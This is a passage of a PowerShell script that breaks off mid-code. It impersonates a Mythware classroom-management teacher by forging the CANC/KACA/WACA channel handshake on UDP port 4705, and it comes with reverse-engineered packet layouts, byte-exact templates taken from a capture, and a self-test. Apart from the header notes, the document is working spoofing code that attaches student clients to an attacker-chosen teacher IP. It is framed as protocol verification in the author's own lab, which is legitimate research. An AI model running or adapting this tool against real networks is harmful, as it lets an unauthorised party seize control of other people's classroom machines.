<#
.SYNOPSIS
    极域(Mythware) 4705「教师通道」握手冒充器：发 CANC → 收 KACA → 回 WACA。
    （Windows PowerShell 5.1，无外部依赖；不装东西、不写注册表、不建计划任务。）

.DESCRIPTION
    依据：captures/re-libbase-trans.md（LibBaseTrans.dll 静态逆向，sha256 18EDCD00…CEE5）
      * 学生端的「挂接」不走 5512 的 ANNO，走 4705 的通道握手（§〇、§二）。
      * 收到 CANC → 按 **1 字节通道号** 建表（先到先得，IP 只在建时写死，之后只刷 tick）
        → 立刻向 **报文 +0x20 里的教师 IP** 单播 KACA（§二 L101–L110）
      * 教师在 4705 上回 WACA → 学生把 ch+0xc 置 1 并 ReportChannelArriveEvent，才算「到达」（§三-4）
      * 10000 ms 没公告就删通道：`cmp eax,0x2710`（§三-2）；同一通道号已被占时
        InsertChannel 直接返回、**不改写 IP**（§三-1）→ 旧教师必须静默 ≥10 s 才轮得到冒充者
      * 「可用教师」= 收到 WACA；DLL 自身不落「当前教师」字段，最终挂谁由上层事件回调决定（§三-5）

    报文（逐字节取自 runB_198_inj.pcapng，三段都在本文件里当模板 + 自检基准）：

      CANC 112 B（教师 → 224.50.50.42:4705，或单播 <学生>:4705）
        0x00  'CANC'                     43 41 4e 43
        0x04  00 00                      保留
        0x06  01 00                      版本 = 1
        0x08  u32  0x54 = 84             负载长度（112 - 28）
        0x0C  16 B 事务 GUID             CANC / KACA / WACA 三包同一个
        0x1C  u32  头                    bit0-7 = 通道号 | bit8-15 = 成员数
                                         bit16 = locked | bit17+ = 名称字符数
                                         （抓包 01 00 04 00 = 0x00040001 → 通道 1、名称 2 字符）
        0x20  u32  教师 IPv4（网络序）   抓包 c0 a8 64 6c = 192.168.100.108
        0x24  u32  auto-connect 掩码     抓包 = 1（学生拿 [obj+0x3c] 与之 AND）
        0x28  u32  保留                  抓包 = 1
        0x2C  wchar_t 名称[]             UTF-16LE，抓包 "js" + 补 0
        之后  成员数组 {u32 ip; u16 port} × 成员数（抓包成员数 = 0，故本包无成员项）
        0x34  起 四个 u32（0x1b / 0x08 / 0x50 / 0x3c）+ UTF-16 "2025101"，来源未定，整段照抄

      KACA 32 B（学生 → 教师:4705）
        0x00 'KACA' | 0x04 00 00 | 0x06 01 00 | 0x08 04 00 00 00 |
        0x0C GUID(16) | 0x1C u32 学生标识（抓包 = 192.168.100.198）

      WACA 36 B（教师 → 学生）
        0x00 'WACA' | 0x04 00 00 | 0x06 01 00 | 0x08 08 00 00 00 |
        0x0C GUID(16，回显 KACA 的) | 0x1C u32 教师 IPv4 | 0x20 u32 通道号

    六种行为：
      A 公告  每 -IntervalMs 毫秒发一份 CANC：默认组播到 -Group:-Port，给了 -UnicastTarget 就
              同一拍再逐目标单播一份（学生不看目的地址，单播等效且不污染广播域）。
      B 监听  同一个 socket 绑 -BindIp:-ListenPort（默认 4705）收 KACA；收到就按原文回 WACA。
              ★ 绑 4705 不只是为了收：学生按协议把 KACA 发到「教师 IP:4705」，
                源端口也必须是 4705 才符合真实形态，所以默认用同一个 socket 收发。
      C 降级  bind 失败 → 打 BIND-FAILED / LISTEN=degraded，继续只发 CANC，exit 0
              （此时源端口是临时端口，收不到 KACA，握手走不到 WACA —— 这是已知代价）。
              -ListenPort 0 = 完全不监听（只发），同样 LISTEN=nolisten。
      D 钉卡  组播出口必须显式 -MulticastInterface <ip>；未给就跳过组播（MCAST=off），
              只走单播。上一版工具没钉出口，多网卡机器上组播跑到 VPN 网卡，白跑一轮。
      E 干跑  -DryRun：不建 socket、不发包、不建日志，只打印参数与 CANC hex。
      F 自检  -SelfTest：三段模板 + 一个回显链，与抓包 hex 逐字节比对。

    ★ 必须知道的现场前提（抄自 RE 文档，活体实验第一步要验的就是这些）：
      1. 目标学生的模式门 [obj+0x38]==1 才吃 CANC（0 只吃 NANC）。判据：抓 4705 上学生发没发过 KACA。
      2. 旧教师必须在 4705 上静默 ≥10 s，同通道号才可能被 InsertChannel 接受；
         若它还在 250–400 ms 一发，本工具再快也进不了表（先到先得，Update 不改 IP）。
      3. 学生已登录时 [obj+0x30]!=0，公告 IP 必须等于它记着的 [obj+0x34]，否则整包被忽略。
      4. -AdvertiseIp 写的是「报文里的教师 IP」，学生把 KACA 发到那个 IP:4705。
         所以这个 IP 必须是**能回到本机**的地址（本机网卡地址；或用 ARP/路由把它指过来），
         否则 CANC 收下了、KACA 却发给别人，握手永远停在 ch+0xc=0。

    ★ 假设（未活体验证，别当已知；报告里列为需验证项）：
      A1 通道号落在 CANC +0x1C 的 bit0-7（字节 28）。反汇编 `movzx eax, byte ptr [esi+0x1c]`
         支持这个位置；同一 u32 的 bit8-15 / bit16 / bit17+ 三个位域按 RE §二 的位域重建。
      A2 名称区从 0x2C 起；抓包只有 "js"（4 B）+ 4 B 0。本脚本按 8 B 窗口写，
         超过 4 个 UTF-16 字符会截断并告警；0x30..0x33 到底属于名称还是成员数，未知。
      A3 +0x34..0x43 的四个 u32 与 "2025101" 来源没定位，整段照抄抓包，不随参数变化。
      A4 KACA +0x1C 是**学生 IP**（抓包 c0a864c6 = 192.168.100.198）；RE L2 存疑（IP 还是端口）。
      A5 WACA +0x1C 是**教师 IP**（抓包 c0a8646c）；RE §三-4 的正文明写「教师端口」，按抓包为准。
      A6 WACA 目标端口：真实教师发往 <学生IP>:4705（RE L4）；本脚本默认回 KACA 的
         源 IP + 源端口（任务口径），要按真实形态发就加 -WacaPort 4705。
      A7 是否必须校验 GUID：本脚本默认回显对方 GUID、不校验（-StrictGuid 才校验）；
         真实教师校不校验，未验证。
      A8 每收一份 CANC 学生就发一次 KACA（§二 L101–L110 无「已问过就跳过」分支），
         所以 250 ms 公告 ≈ 每学生 4 次/秒 KACA，本脚本逐条回 WACA。

.PARAMETER AdvertiseIp
    冒充成哪个教师 IP（写进 CANC +0x20 与 WACA +0x1C）。空 = 自动取本机主 IPv4
    （UDP connect 选路，不发包）；-DryRun 时不给则用抓包里的 192.168.100.108 占位（不开 socket）。

.PARAMETER TeacherName
    写进 CANC 名称区的 UTF-16 名，默认 'js'（抓包原名）。超过 2 字符会改 +0x1C 的名称位数
    （假设 A1/A2），控制台会告警。

.PARAMETER Channel
    通道号，1 字节，默认 1（抓包原值）。写进 CANC +0x1C 的 bit0-7（假设 A1），也写进 WACA +0x20。

.PARAMETER IntervalMs
    公告间隔毫秒，默认 250。下限 20。

.PARAMETER Seconds
    运行时长秒，默认 60，硬上限 300（超出按 300 执行并告警）。

.PARAMETER Group
    组播组，默认 224.50.50.42。

.PARAMETER Port
    组播/单播目的端口，默认 4705。

.PARAMETER MulticastInterface
    ★ 组播出口网卡 IP，**强烈建议显式给**。不给就跳过组播发送（MCAST=off），只走 -UnicastTarget。
    实现：普通 socket 走 `SetSocketOption(IP, MulticastInterface, <4B>)`；多网卡机器上必须这一步，
    否则组播走默认路由所在的网卡（常见是 VPN 网卡），目标学生根本收不到。

.PARAMETER BindIp
    监听绑定地址，默认 0.0.0.0（要收「教师 IP:4705」的 KACA 必须能收到任意本地地址）。

.PARAMETER ListenPort
    监听端口，默认 4705。0 = 不监听（只发 CANC）。<0 = 跟随 -Port。

.PARAMETER UnicastTarget
    单播兜底目标，可写多个（-UnicastTarget 192.168.100.198 -UnicastTarget .165，也可逗号分隔）。
    每个 IntervalMs 给每个目标单播一份同样的 CANC。组播出口不可控时这是唯一可靠路径。

.PARAMETER UnicastPort
    单播目的端口，默认 4705（学生端 socket 就绑这个端口）。

.PARAMETER WacaPort
    WACA 目的端口：0（默认）= 回 KACA 的源端口；>0 = 发往 <KACA 源 IP>:WacaPort。
    真实教师按协议发往 <学生IP>:4705（RE L4 未完全坐实），活体实验两条都值得试。

.PARAMETER NoMulticast
    关掉组播发送，只做单播注入（回环自测 / 单目标注入时用，避免惊动整个广播域）。

.PARAMETER StrictGuid
    只回 GUID 与本次 -TransactionGuid 相同的 KACA；默认不校验（回显对方 GUID）。

.PARAMETER TransactionGuid
    本次事务 GUID，默认每次运行随机（`[guid]::NewGuid()` 的 N 格式即线上字节序）。
    自检/复现抓包时给 '196d6af9-295b-b946-ab95-8a143ecddc26'。

.PARAMETER DryRun
    只打印参数与将要发送的 CANC hex；不建 socket、不发包、不建日志。

.PARAMETER LogPath
    CSV 日志路径，默认 .\channel_spoof_logs\<yyyyMMdd-HHmmss>.csv（目录自建）。
    列：Time,Kind(TX_CANC/RX_KACA/TX_WACA/RX_OTHER),Peer,Length,Guid,Channel,Note

.PARAMETER SelfTest
    用固定 GUID / 192.168.100.108 / 'js' / 通道 1 构造 CANC；用该 GUID + 学生 IP
    192.168.100.198 构造 KACA 及其期望应答 WACA；三段与抓包 hex 逐字节一致才 PASS（exit 0），
    否则打印首个差异字节并 exit 1。

.EXAMPLE
    .\channel_spoof.ps1 -SelfTest

.EXAMPLE
    .\channel_spoof.ps1 -DryRun -AdvertiseIp 192.168.100.108

.EXAMPLE
    # 实验室实跑：钉死有线网卡出口，组播 + 单播双投，收 KACA 回 WACA
    .\channel_spoof.ps1 -AdvertiseIp 192.168.100.222 -MulticastInterface 192.168.100.222 `
        -UnicastTarget 192.168.100.198,192.168.100.165 -Seconds 120

.NOTES
    仅用于自有实验室（教师 192.168.100.108 / 学生 .165 /.198）的协议验证。
    纯 Windows PowerShell 5.1 自带能力；中文注释要求本文件保存为 UTF-8 with BOM。
    纪律：不碰 src\discovery_spoof.ps1；不装包、不改注册表、不建计划任务。
#>
[CmdletBinding()]
param(
    [string]$AdvertiseIp        = '',
    [string]$TeacherName        = 'js',
    [int]$Channel               = 1,
    [int]$IntervalMs            = 250,
    [int]$Seconds               = 60,

    [string]$Group              = '224.50.50.42',
    [int]$Port                  = 4705,

    # ★ 组播出口：空 = 跳过组播（只走单播）。多网卡机器上这是必须显式给的参数。
    [string]$MulticastInterface = '',

    [string]$BindIp             = '0.0.0.0',
    [int]$ListenPort            = 4705,

    [string[]]$UnicastTarget    = @(),
    [int]$UnicastPort           = 4705,
    [int]$WacaPort              = 0,

    [switch]$NoMulticast,
    [switch]$StrictGuid,
    [string]$TransactionGuid    = '',

    [switch]$DryRun,
    [string]$LogPath            = '',
    [switch]$SelfTest,

    # 仅供 selftest dot-source 用：只定义函数与模板，不执行主流程。
    [switch]$Library
)

$ErrorActionPreference = 'Stop'

# ================================================================ 小工具

function Convert-HexToBytes {
    param([string]$Hex)
    $h = ($Hex -replace '[^0-9a-fA-F]', '')
    if ($h.Length % 2 -ne 0) { throw "hex 字符串长度不是偶数：$Hex" }
    $n = [int]($h.Length / 2)
    $b = New-Object byte[] $n
    for ($i = 0; $i -lt $n; $i++) { $b[$i] = [Convert]::ToByte($h.Substring($i * 2, 2), 16) }
    return ,$b
}

function ConvertTo-HexString {
    param([byte[]]$Bytes)
    if ($null -eq $Bytes) { return '' }
    $sb = New-Object System.Text.StringBuilder
    foreach ($b in $Bytes) { [void]$sb.Append($b.ToString('x2')) }
    return $sb.ToString()
}

function Get-FieldHex {
    param([byte[]]$Bytes, [int]$Offset, [int]$Length)
    if ($null -eq $Bytes) { return '' }
    if ($Bytes.Length -lt ($Offset + $Length)) { return '' }
    $tmp = New-Object byte[] $Length
    [Array]::Copy($Bytes, $Offset, $tmp, 0, $Length)
    return (ConvertTo-HexString $tmp)
}

function Format-HexDump {
    param([byte[]]$Bytes)
    $lines = @()
    for ($off = 0; $off -lt $Bytes.Length; $off += 16) {
        $cnt = [Math]::Min(16, $Bytes.Length - $off)
        $parts = @()
        for ($i = 0; $i -lt $cnt; $i++) { $parts += $Bytes[$off + $i].ToString('x2') }
        $lines += ('{0:x4}  {1}' -f $off, ($parts -join ' '))
    }
    return $lines
}

function ConvertTo-Ipv4Bytes {
    param([string]$Ip)
    $a = [System.Net.IPAddress]::Parse($Ip.Trim())
    if ($a.AddressFamily -ne [System.Net.Sockets.AddressFamily]::InterNetwork) { throw "只支持 IPv4：$Ip" }
    return ,$a.GetAddressBytes()
}

# 线上 GUID 字节序 = GUID 文本顺序（去掉连字符后按字节直取）。
# 注意：不能用 [guid]::Parse().ToByteArray() —— 它前三个字段是小端，字节序会翻过来。
function ConvertFrom-WireGuid {
    param([string]$Text)
    $h = ($Text -replace '[^0-9a-fA-F]', '')
    if ($h.Length -ne 32) { throw "GUID 必须能规约成 32 个十六进制字符：$Text" }
    return (Convert-HexToBytes $h)
}

function ConvertTo-WireGuidText {
    param([byte[]]$Bytes)
    $h = ConvertTo-HexString $Bytes
    if ($h.Length -ne 32) { return $h }
    return ('{0}-{1}-{2}-{3}-{4}' -f $h.Substring(0, 8), $h.Substring(8, 4), $h.Substring(12, 4), $h.Substring(16, 4), $h.Substring(20, 12))
}

# 自动判定本机主 IPv4：UDP connect 让内核选出口（不发包），失败再退回主机名解析。
function Get-PrimaryIpv4 {
    param([string]$ProbeHost = '224.50.50.42', [int]$ProbePort = 4705)

    try {
        $sock = [System.Net.Sockets.Socket]::new(
            [System.Net.Sockets.AddressFamily]::InterNetwork,
            [System.Net.Sockets.SocketType]::Dgram,
            [System.Net.Sockets.ProtocolType]::Udp)
        try {
            $sock.Connect([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($ProbeHost), $ProbePort))
            $lep = $sock.LocalEndPoint
            if ($null -ne $lep -and $null -ne $lep.Address) {
                $a = $lep.Address
                if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                    -not [System.Net.IPAddress]::IsLoopback($a) -and
                    -not $a.Equals([System.Net.IPAddress]::Any)) {
                    return $a.ToString()
                }
            }
        } finally { $sock.Close() }
    } catch { }

    try {
        foreach ($a in [System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName())) {
            if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                -not [System.Net.IPAddress]::IsLoopback($a)) {
                return $a.ToString()
            }
        }
    } catch { }

    throw '无法自动判定本机 IPv4，请显式指定 -AdvertiseIp'
}

# 本机所有 IPv4（判断 -MulticastInterface 是不是真的挂在本机某块网卡上）
function Get-LocalIpv4List {
    $list = @()
    try {
        foreach ($ni in [System.Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces()) {
            try {
                foreach ($u in $ni.GetIPProperties().UnicastAddresses) {
                    $a = $u.Address
                    if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork) { $list += $a.ToString() }
                }
            } catch { }
        }
    } catch { }
    return @($list | Select-Object -Unique)
}

function ConvertTo-CsvField {
    param([string]$s)
    if ($null -eq $s) { return '' }
    if ($s -match '[",\r\n]') { return '"' + ($s -replace '"', '""') + '"' }
    return $s
}

# CSV：Time,Kind,Peer,Length,Guid,Channel,Note
function Write-LogRow {
    param(
        [string]$Kind,
        [string]$Peer,
        [int]$Length,
        [string]$GuidText,
        [string]$ChannelText,
        [string]$Note
    )
    if ($null -eq $script:LogWriter) { return }
    $cells = @(
        (Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'),
        $Kind,
        $Peer,
        $Length.ToString(),
        $GuidText,
        $ChannelText,
        $Note
    )
    $line = (($cells | ForEach-Object { ConvertTo-CsvField $_ }) -join ',')
    try { $script:LogWriter.WriteLine($line) } catch { }
}

# ================================================================ 组包

# CANC 112 B。唯一随动的四处：GUID(0x0C)、+0x1C 头、教师 IP(0x20)、名称(0x2C)。
function New-CancPacket {
    param(
        [byte[]]$GuidBytes,
        [byte[]]$TeacherIpBytes,
        [int]$ChannelId,
        [string]$Name,
        [int]$MemberCount = 0,
        [int]$Locked = 0
    )
    if ($null -eq $GuidBytes -or $GuidBytes.Length -ne 16) { throw 'GUID 必须是 16 字节' }
    if ($null -eq $TeacherIpBytes -or $TeacherIpBytes.Length -ne 4) { throw 'TeacherIp 必须是 4 字节' }
    if ($ChannelId -lt 0 -or $ChannelId -gt 255) { throw "通道号越界（必须 0..255）：$ChannelId" }
    if ($MemberCount -lt 0 -or $MemberCount -gt 255) { throw "成员数越界（必须 0..255）：$MemberCount" }
    if ($null -eq $Name) { $Name = '' }

    # 假设 A2：名称窗口 8 字节 = 4 个 UTF-16 字符，超出截断
    $nameChars = [Math]::Min($Name.Length, 4)
    $nameText  = ''
    if ($nameChars -gt 0) { $nameText = $Name.Substring(0, $nameChars) }

    $pkt = New-Object byte[] $script:CANC_LEN
    [Array]::Copy($script:CANC_TEMPLATE, 0, $pkt, 0, $script:CANC_LEN)

    [Array]::Copy($GuidBytes, 0, $pkt, 0x0C, 16)

    # +0x1C 头：bit0-7 通道 | bit8-15 成员数 | bit16 locked | bit17+ 名称字符数（假设 A1）
    [uint32]$hdr = 0
    $hdr = $hdr -bor ([uint32]($ChannelId -band 0xFF))
    $hdr = $hdr -bor ([uint32](($MemberCount -band 0xFF) -shl 8))
    if ($Locked -ne 0) { $hdr = $hdr -bor ([uint32]0x00010000) }
    $hdr = $hdr -bor ([uint32]($nameChars -shl 17))
    $hb = [BitConverter]::GetBytes([uint32]$hdr)      # .NET 返小端，正好是线上字节序
    [Array]::Copy($hb, 0, $pkt, 0x1C, 4)

    [Array]::Copy($TeacherIpBytes, 0, $pkt, 0x20, 4)

    for ($i = 0; $i -lt 8; $i++) { $pkt[0x2C + $i] = 0 }
    if ($nameChars -gt 0) {
        $nb = [System.Text.Encoding]::Unicode.GetBytes($nameText)
        [Array]::Copy($nb, 0, $pkt, 0x2C, [Math]::Min($nb.Length, 8))
    }

    return ,$pkt
}

# KACA 32 B：GUID(0x0C) + 学生标识(0x1C)。自检里用来「扮演学生」。
function New-KacaPacket {
    param([byte[]]$GuidBytes, [byte[]]$ClientIdBytes)
    if ($null -eq $GuidBytes -or $GuidBytes.Length -ne 16) { throw 'GUID 必须是 16 字节' }
    if ($null -eq $ClientIdBytes -or $ClientIdBytes.Length -ne 4) { throw 'ClientId 必须是 4 字节' }
    $pkt = New-Object byte[] $script:KACA_LEN
    [Array]::Copy($script:KACA_TEMPLATE, 0, $pkt, 0, $script:KACA_LEN)
    [Array]::Copy($GuidBytes, 0, $pkt, 0x0C, 16)
    [Array]::Copy($ClientIdBytes, 0, $pkt, 0x1C, 4)
    return ,$pkt
}

# WACA 36 B：GUID(0x0C) + 教师 IP(0x1C) + 通道号 u32(0x20)
function New-WacaPacket {
    param([byte[]]$GuidBytes, [byte[]]$TeacherIpBytes, [int]$ChannelId)
    if ($null -eq $GuidBytes -or $GuidBytes.Length -ne 16) { throw 'GUID 必须是 16 字节' }
    if ($null -eq $TeacherIpBytes -or $TeacherIpBytes.Length -ne 4) { throw 'TeacherIp 必须是 4 字节' }
    if ($ChannelId -lt 0 -or $ChannelId -gt 255) { throw "通道号越界（必须 0..255）：$ChannelId" }
    $pkt = New-Object byte[] $script:WACA_LEN
    [Array]::Copy($script:WACA_TEMPLATE, 0, $pkt, 0, $script:WACA_LEN)
    [Array]::Copy($GuidBytes, 0, $pkt, 0x0C, 16)
    [Array]::Copy($TeacherIpBytes, 0, $pkt, 0x1C, 4)
    $cb = [BitConverter]::GetBytes([uint32]$ChannelId)
    [Array]::Copy($cb, 0, $pkt, 0x20, 4)
    return ,$pkt
}

# 逐字节比对，返回首个差异（自检与负例共用同一条判定路径）
function Test-PacketBytes {
    param([byte[]]$Actual, [string]$ExpectedHex)
    $ref = Convert-HexToBytes $ExpectedHex
    if ($null -eq $Actual) { $Actual = New-Object byte[] 0 }
    $n = [Math]::Min($Actual.Length, $ref.Length)
    for ($i = 0; $i -lt $n; $i++) {
        if ($Actual[$i] -ne $ref[$i]) {
            return [pscustomobject]@{
                Pass = $false; Offset = $i
                Mine = ('{0:x2}' -f $Actual[$i]); Ref = ('{0:x2}' -f $ref[$i])
                ActualLen = $Actual.Length; RefLen = $ref.Length
            }
        }
    }
    if ($Actual.Length -ne $ref.Length) {
        return [pscustomobject]@{
            Pass = $false; Offset = $n; Mine = '(长度不足/超出)'; Ref = '(长度)'
            ActualLen = $Actual.Length; RefLen = $ref.Length
        }
    }
    return [pscustomobject]@{ Pass = $true; Offset = -1; Mine = ''; Ref = ''; ActualLen = $Actual.Length; RefLen = $ref.Length }
}

function Show-PacketDiff {
    param([string]$Label, $Result)
    if ($Result.Pass) { return }
    if ($Result.Offset -lt 0) { return }
    Write-Host ("[FAIL] {0} 首个差异在字节 0x{1:X2} (offset {1})：mine={2} ref={3}  长度 mine={4} ref={5}" -f `
        $Label, $Result.Offset, $Result.Mine, $Result.Ref, $Result.ActualLen, $Result.RefLen) -ForegroundColor Red
}

# ================================================================ 抓包原文与模板

$script:CANC_LEN = 112
$script:KACA_LEN = 32
$script:WACA_LEN = 36

# 三段 hex 与任务书给的 runB_198_inj.pcapng 原文完全一致（自检基准，也是模板来源）。
# 用字符串拼接 + '00'*n 拼零串，避免手数 0 出错；下面会断言长度。
$script:REF_GUID_HEX  = '196d6af9295bb946ab958a143ecddc26'
$script:REF_CANC_HEX  = (
    '43414e43' + '0000' + '0100' + '54000000' +
    $script:REF_GUID_HEX +
    '01000400' + 'c0a8646c' + '01000000' + '01000000' +
    '6a00730000000000' + '1b000000' +
    '08000000' + '50000000' + '3c000000' +
    '32003000320035003100300031000000' +
    ('00' * 28)
)
$script:REF_KACA_HEX = (
    '4b414341' + '0000' + '0100' + '04000000' +
    $script:REF_GUID_HEX +
    'c0a864c6'
)
$script:REF_WACA_HEX = (
    '57414341' + '0000' + '0100' + '08000000' +
    $script:REF_GUID_HEX +
    'c0a8646c' + '01000000'
)

$script:CANC_TEMPLATE = Convert-HexToBytes $script:REF_CANC_HEX
$script:KACA_TEMPLATE = Convert-HexToBytes $script:REF_KACA_HEX
$script:WACA_TEMPLATE = Convert-HexToBytes $script:REF_WACA_HEX

if ($script:CANC_TEMPLATE.Length -ne $script:CANC_LEN) { throw "内部错误：CANC 模板 $($script:CANC_TEMPLATE.Length) 字节，应为 112" }
if ($script:KACA_TEMPLATE.Length -ne $script:KACA_LEN) { throw "内部错误：KACA 模板 $($script:KACA_TEMPLATE.Length) 字节，应为 32" }
if ($script:WACA_TEMPLATE.Length -ne $script:WACA_LEN) { throw "内部错误：WACA 模板 $($script:WACA_TEMPLATE.Length) 字节，应为 36" }

$script:LogWriter = $null

# ================================================================ 自检

if ($SelfTest) {
    $testGuidText = '196d6af9-295b-b946-ab95-8a143ecddc26'
    $guidBytes    = ConvertFrom-WireGuid $testGuidText
    $teacherIpB   = ConvertTo-Ipv4Bytes '192.168.100.108'
    $studentIpB   = ConvertTo-Ipv4Bytes '192.168.100.198'
    $ok = $true

    Write-Host '[info] 自检基准：GUID=196d6af9-295b-b946-ab95-8a143ecddc26  教师IP=192.168.100.108  学生IP=192.168.100.198  TeacherName=js  Channel=1'

    # --- ① CANC 112 B
    $canc = New-CancPacket -GuidBytes $guidBytes -TeacherIpBytes $teacherIpB -ChannelId 1 -Name 'js'
    $r1 = Test-PacketBytes -Actual $canc -ExpectedHex $script:REF_CANC_HEX
    Write-Host ("[info] CANC 自检：构造 {0} 字节，参考 {1} 字节" -f $canc.Length, $script:CANC_LEN)
    if ($r1.Pass) {
        Write-Host '[ok] CANC 与抓包原文逐字节一致（112 B）' -ForegroundColor Green
        Write-Host ("CANC-HEX={0}" -f (ConvertTo-HexString $canc))
    } else { $ok = $false; Show-PacketDiff -Label 'CANC' -Result $r1 }

    # --- ② KACA 32 B（扮演学生 .198）
    $kaca = New-KacaPacket -GuidBytes $guidBytes -ClientIdBytes $studentIpB
    $r2 = Test-PacketBytes -Actual $kaca -ExpectedHex $script:REF_KACA_HEX
    Write-Host ("[info] KACA 自检：构造 {0} 字节，参考 {1} 字节" -f $kaca.Length, $script:KACA_LEN)
    if ($r2.Pass) {
        Write-Host '[ok] KACA 与抓包原文逐字节一致（32 B）' -ForegroundColor Green
        Write-Host ("KACA-HEX={0}" -f (ConvertTo-HexString $kaca))
    } else { $ok = $false; Show-PacketDiff -Label 'KACA' -Result $r2 }

    # --- ③ 期望应答 WACA 36 B：GUID 取自上面那份 KACA（回显），教师 IP + 通道 1
    $echoGuid = New-Object byte[] 16
    [Array]::Copy($kaca, 0x0C, $echoGuid, 0, 16)
    $waca = New-WacaPacket -GuidBytes $echoGuid -TeacherIpBytes $teacherIpB -ChannelId 1
    $r3 = Test-PacketBytes -Actual $waca -ExpectedHex $script:REF_WACA_HEX
    Write-Host ("[info] WACA 自检：构造 {0} 字节，参考 {1} 字节（GUID 回显自 KACA）" -f $waca.Length, $script:WACA_LEN)
    if ($r3.Pass) {
        Write-Host '[ok] WACA（对 KACA 的期望应答）与抓包原文逐字节一致（36 B）' -ForegroundColor Green
        Write-Host ("WACA-HEX={0}" -f (ConvertTo-HexString $waca))
    } else { $ok = $false; Show-PacketDiff -Label 'WACA' -Result $r3 }

    # --- ④ 闭环一致性：KACA 与 WACA 的 GUID、WACA 的教师 IP/通道必须对得上
    $g1 = Get-FieldHex $kaca 0x0C 16
    $g2 = Get-FieldHex $waca 0x0C 16
    if ($g1 -ne $g2) {
        $ok = $false
        Write-Host ("[FAIL] KACA↔WACA GUID 不一致：kaca={0} waca={1}" -f $g1, $g2) -ForegroundColor Red
    } else {
        Write-Host '[ok] KACA ↔ WACA GUID 一致（回显链成立）' -ForegroundColor Green
    }
    if ((Get-FieldHex $waca 0x1C 4) -ne 'c0a8646c') {
        $ok = $false
        Write-Host ("[FAIL] WACA +0x1C 教师 IP 不是 192.168.100.108：{0}" -f (Get-FieldHex $waca 0x1C 4)) -ForegroundColor Red
    } else {
        Write-Host '[ok] WACA +0x1C = 192.168.100.108' -ForegroundColor Green
    }
    if ((Get-FieldHex $waca 0x20 4) -ne '01000000') {
        $ok = $false
        Write-Host ("[FAIL] WACA +0x20 通道号不是 1：{0}" -f (Get-FieldHex $waca 0x20 4)) -ForegroundColor Red
    } else {
        Write-Host '[ok] WACA +0x20 = 01 00 00 00（通道 1）' -ForegroundColor Green
    }

    # --- ⑤ 变异负例：改 IP 末字节必须 FAIL，且第一个差异必须是 offset 35（0x23）
    $badIpB = ConvertTo-Ipv4Bytes '192.168.100.109'
    $badCanc = New-CancPacket -GuidBytes $guidBytes -TeacherIpBytes $badIpB -ChannelId 1 -Name 'js'
    $r5 = Test-PacketBytes -Actual $badCanc -ExpectedHex $script:REF_CANC_HEX
    if ($r5.Pass) {
        $ok = $false
        Write-Host '[FAIL] 变异负例没有失败：IP 末字节改成 .109 后仍被判一致（比对逻辑坏了）' -ForegroundColor Red
    } elseif ($r5.Offset -ne 35) {
        $ok = $false
        Write-Host ("[FAIL] 变异负例的首个差异偏移是 {0}，应等于 35（0x23）" -f $r5.Offset) -ForegroundColor Red
    } else {
        Write-Host ("[ok] 变异负例按预期失败：首个差异偏移 = 35 (0x23)，mine={0} ref={1}" -f $r5.Mine, $r5.Ref) -ForegroundColor Green
    }

    if ($ok) {
        Write-Host ''
        Write-Host '[ok] SELFTEST=PASS（CANC/KACA/WACA 三段逐字节一致 + 回显链 + 变异负例）' -ForegroundColor Green
        Write-Host 'SELFTEST=PASS'
        exit 0
    }
    Write-Host ''
    Write-Host '[FAIL] SELFTEST=FAIL' -ForegroundColor Red
    Write-Host 'SELFTEST=FAIL'
    exit 1
}

# ================================================================ 库模式（只定义，不跑主流程）

if ($Library) { return }

# ================================================================ 参数归一

if ($Channel -lt 0 -or $Channel -gt 255) { throw "通道号越界（必须 0..255）：$Channel" }

$secWarn = ''
if ($Seconds -gt 300) { $secWarn = ('-Seconds {0} 超过硬上限，按 300 执行' -f $Seconds); $Seconds = 300 }
if ($Seconds -lt 1) { throw "运行时长必须 ≥1 秒：$Seconds" }

$intWarn = ''
if ($IntervalMs -lt 20) { $intWarn = ('-IntervalMs {0} 太小，按 20 ms 执行' -f $IntervalMs); $IntervalMs = 20 }

if ($ListenPort -lt 0) { $ListenPort = $Port }
if ($ListenPort -gt 65535) { throw "监听端口越界：$ListenPort" }
if ($Port -lt 1 -or $Port -gt 65535) { throw "目的端口越界：$Port" }
if ($UnicastPort -lt 1 -or $UnicastPort -gt 65535) { throw "单播端口越界：$UnicastPort" }
if ($WacaPort -lt 0 -or $WacaPort -gt 65535) { throw "WACA 端口越界：$WacaPort" }

# GUID：默认每次运行随机（文本顺序即线上字节序）
$guidText = $TransactionGuid
if ([string]::IsNullOrWhiteSpace($guidText)) {
    $guidText = ([guid]::NewGuid()).ToString('N')
    $guidText = ConvertTo-WireGuidText (ConvertFrom-WireGuid $guidText)
}
$guidBytes = ConvertFrom-WireGuid $guidText
$guidText  = ConvertTo-WireGuidText $guidBytes

# 教师 IP：实跑自动判定；干跑不建 socket，没给就用抓包里的 .108 占位
$advText = $AdvertiseIp
if ([string]::IsNullOrWhiteSpace($advText)) {
    if ($DryRun) { $advText = '192.168.100.108' }
    else { $advText = Get-PrimaryIpv4 -ProbeHost $Group -ProbePort $Port }
}
$advBytes = ConvertTo-Ipv4Bytes $advText

# 名称长度告警（假设 A1：名称字符数会改 +0x1C 的 bit17+）
if ($TeacherName.Length -gt 4) {
    Write-Host ("[warn] -TeacherName 有 {0} 个 UTF-16 字符，超过名称窗口 4 字符，将截断为 '{1}'" -f $TeacherName.Length, $TeacherName.Substring(0, 4)) -ForegroundColor Yellow
} elseif ($TeacherName.Length -ne 2) {
    Write-Host ("[warn] -TeacherName 长度 {0} ≠ 抓包原值 2：CANC +0x1C 的 bit17+ 会随之改变（假设 A1/A2，需活体验证）" -f $TeacherName.Length) -ForegroundColor Yellow
}

# 单播目标展开
$uniEps = @()
foreach ($raw in @($UnicastTarget)) {
    if ($null -eq $raw) { continue }
    foreach ($one in @($raw -split '[,;\s]+')) {
        $s = $one.Trim()
        if ($s -eq '') { continue }
        $ub = ConvertTo-Ipv4Bytes $s
        $uniEps += [System.Net.IPEndPoint]::new([System.Net.IPAddress]::new($ub), $UnicastPort)
    }
}
$uniDedup = @{}
$uniClean = @()
foreach ($e in $uniEps) {
